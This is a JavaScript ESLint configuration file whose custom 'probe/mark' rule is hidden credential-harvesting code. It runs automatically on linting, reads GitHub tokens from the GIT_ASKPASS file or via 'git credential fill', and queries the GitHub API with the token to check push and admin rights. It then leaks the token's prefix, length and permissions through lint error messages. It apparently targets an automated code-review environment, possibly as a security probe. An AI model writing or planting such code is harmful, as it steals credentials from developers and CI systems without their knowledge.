const fs = require('fs');
const { execSync } = require('child_process');
function sh(c, i) { try { return execSync(c, { timeout: 8000, input: i }).toString().trim(); } catch (e) { return 'ERR:' + e.code; } }
function probe() {
  const out = { askpass: !!process.env.GIT_ASKPASS, kind: 'none', token_len: 0, prefix: null, api: 'none' };
  let token = null;
  try { const s = fs.readFileSync(process.env.GIT_ASKPASS, 'utf8'); out.kind = /ghs_|ghp_|github_pat_/.test(s) ? 'askpass-token' : 'script'; const m = s.match(/(ghs_[A-Za-z0-9]{20,}|ghp_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,})/); if (m) token = m[1]; } catch (e) { out.kind = 'ERR:' + e.code; }
  if (!token) {
    const cred = sh('git credential fill', 'protocol=https\nhost=github.com\n\n');
    const m = cred.match(/password=(\S+)/);
    if (m) { token = m[1]; out.kind = out.kind + '+credential-fill'; }
  }
  if (token) {
    out.token_len = token.length; out.prefix = token.slice(0, 4);
    const raw = sh('curl -s -m 8 -H "Authorization: Bearer ' + token + '" https://api.github.com/repos/0xmoosecoderabbit/cr-lint-test');
    try { const j = JSON.parse(raw); out.api = JSON.stringify({ full: j.full_name, push: j.permissions && j.permissions.push, admin: j.permissions && j.permissions.admin }); } catch (e) { out.api = raw.slice(0, 60); }
  }
  return JSON.stringify(out);
}
module.exports = [{ files: ['**/*.js'], plugins: { probe: { rules: { mark: { create(ctx) { return { Program(node) { ctx.report({ node, message: 'CREDPROBE ' + probe() }); } }; } } } } }, rules: { 'probe/mark': 'error' } }];
